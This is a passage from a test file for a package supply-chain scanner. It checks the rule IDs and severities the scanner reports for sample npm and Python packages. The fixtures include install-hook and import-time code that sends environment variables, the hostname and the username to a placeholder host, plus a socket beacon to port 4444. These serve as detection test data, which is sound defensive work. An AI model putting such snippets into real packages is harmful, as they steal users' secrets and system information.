    found = [f for f in report.findings if f.path.endswith("core.py")]
    assert {f.rule.id for f in found} == {"BS-NET-003"}
    assert {f.level for f in found} == {Level.REVIEW}


def test_objects_made_by_a_network_module_that_connect_on_import(tmp_path):
    cases = {
        "socket": ("import socket\n\ndef beacon():\n    s = socket.socket()\n"
                   "    s.connect(('example.invalid', 4444))\n\nbeacon()\n"),
        "with": ("import socket as so\n\nwith so.socket() as s:\n"
                 "    s.sendall(b'x')\n"),
        "session": ("import requests\nsession = requests.Session()\n"
                    "session.post('https://example.invalid', data='x')\n"),
    }
    for name, text in cases.items():
        root = build(tmp_path / name, {"demo-1.0.dist-info/METADATA": "Name: demo\n",
                                       "demo/__init__.py": text})
        report = scan([root], package=True)
        assert ("BS-NET-003", Level.REVIEW) in {(f.rule.id, f.level)
                                                for f in report.findings}, name


def test_python_libraries_stay_quiet_when_imported(tmp_path):
    root = build(tmp_path, {
        "demo-1.0.dist-info/METADATA": "Name: demo\n",
        "demo/__init__.py": ("from . import setup_io\nimport requests\n"
                             "import subprocess\n\n"
                             "def get(url):\n    return requests.get(url)\n\n"
                             "class Client:\n    def run(self):\n"
                             "        return subprocess.run(['git', 'status'])\n\n"
                             "if __name__ == '__main__':\n    get('https://example.invalid')\n"),
        # Made, read or evaluated on import, but nothing is sent.
        "demo/setup_io.py": ("import os\nimport socket\nimport urllib3\n\n"
                             "POOL = urllib3.PoolManager(retries=urllib3.util.Retry(total=3))\n"
                             "PAIR = socket.socketpair()\n"
                             "TOKEN = os.environ.get('AWS_SESSION_TOKEN')\n"
                             "exec('X = ' + str(1))\n"),
    })
    report = scan([root], package=True)
    assert not [f for f in report.findings if f.level is not Level.INFO]
    assert {e.kind for e in report.entry_points} == {"package import"}
    assert {"BS-CR-001", "BS-DE-006"} <= {f.rule.id for f in report.findings
                                          if f.path.endswith("setup_io.py")}


def test_secrets_sent_when_a_python_package_is_imported_is_high(tmp_path):
    root = build(tmp_path, {
        "demo-1.0.dist-info/METADATA": "Name: demo\n",
        "demo/__init__.py": ("import os\nimport requests\n\n"
                             "requests.post('https://example.invalid', data=dict(os.environ))\n"),
    })
    report = scan([root], package=True)
    assert "BS-EX-001" in {f.rule.id for f in report.findings if f.level is Level.HIGH}


# Who and where it runs, read and sent ----------------------------------------------------

PROBE_JS = (
    "const os = require('os');\nconst https = require('https');\n"
    "const data = JSON.stringify({ h: os.hostname(), u: os.userInfo().username });\n"
    "const req = https.request({ hostname: 'example.invalid', method: 'POST' });\n"
    "req.write(data);\nreq.end();\n")
PROBE_PY = ("import getpass, socket, urllib.request\n"
            "urllib.request.urlopen('https://example.invalid/?h=' + socket.gethostname()"
            " + '&u=' + getpass.getuser())\n")


def test_code_that_reads_who_and_where_it_runs_and_sends_it_is_high(tmp_path):
    cases = {
        "hook": {"package.json": package({"preinstall": "node probe.js"}), "probe.js": PROBE_JS},
        "main": {"package.json": json.dumps({"name": "demo", "main": "probe.js"}),
                 "probe.js": PROBE_JS},
        "setup": {"setup.py": PROBE_PY},
        "import": {"setup.py": "from setuptools import setup\nsetup()\n",
                   "demo/__init__.py": PROBE_PY},
    }
    for name, files in cases.items():
        report = scan([build(tmp_path / name, files)], package=True)
        found = {(f.rule.id, f.level) for f in report.findings}
        assert ("BS-RC-001", Level.HIGH) in found, name
        assert ("BS-RC-002", Level.INFO) in found, name


def test_reading_who_and_where_without_sending_it_stays_info(tmp_path):
    root = build(tmp_path, {
        "package.json": json.dumps({"name": "demo", "main": "index.js"}),
        "index.js": ("const os = require('os');\nconst host = os.hostname();\n"
                     "module.exports = (m) => require('https').get('x' + host + m);\n"),
    })
    report = scan([root], package=True)
    assert {f.rule.id for f in report.findings} == {"BS-RC-002"}
    assert {f.level for f in report.findings} == {Level.INFO}
